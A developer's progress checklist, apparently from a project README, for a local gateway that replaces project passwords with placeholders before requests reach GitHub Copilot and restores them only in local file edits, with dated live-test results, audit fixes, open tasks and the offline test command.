      2026-11-28, three prompts of ≤ 7 words:
      - `cat config/app.yaml`: Air side showed the real password; the model got `<SECRET_6>`.
      - Rename a key: the edit landed in the real file.
      - Sort the keys: the model's `apply_patch` contained `password: "<SECRET_6>"`, and the real file kept the real
        password.
      The password appeared in 0 of 42 saved request/response bodies; telemetry was answered locally every time.
- [x] One vault per project, numbered from `<SECRET_1>` (challenge text: one mapping per repo). Live
      with Copilot, two projects: each password was `<SECRET_1>` in its own vault, and neither appeared in any body.
- [x] No restore into shell/web tool calls, and no learning from Copilot's system prompt.
      Live (2026-11-28): the vault holds only the repo's password, and a turn masked 1 occurrence instead of 23.
      The live run caught a crash the trimmed fixtures missed: `response.created` echoes tool schemas with
      `"type": ["string", "null"]`. That's fixed and covered by a regression test, and the three full captured
      streams pass offline. Copilot wouldn't type the value into a shell command when asked (it scripted around it
      or refused), so the shell rule is covered by offline tests only.
- [x] Audit fixes, 2026-11-29, offline tests only (not run against Copilot): fail closed for a project whose
      vault can't be opened, WebSocket answers saved, body ids unique across processes, trailing-dot hosts
      masked, connection closed on a gateway error mid-answer, data URL attachments checked inside, scan cache
      checked against value hashes, more tool-call shapes under the tool policy, agent shutdown without hangs,
      model-view fixed and tested.
- [ ] Check in Air: `bin/install-air "Co-Co Mellum Live" gateway-live`, restart the IDE, pick the agent.
- [ ] Decide: mask or refuse secrets in the request line and headers (only bodies are masked now).
- [ ] Later: Mellum2 as the intermediary that builds the masked requests.

Tests (offline, temporary `MPG_CACHE`): `MPG_DETECTOR=regex python3 -m unittest discover -s live-gateway -p 'test_*.py' -v`
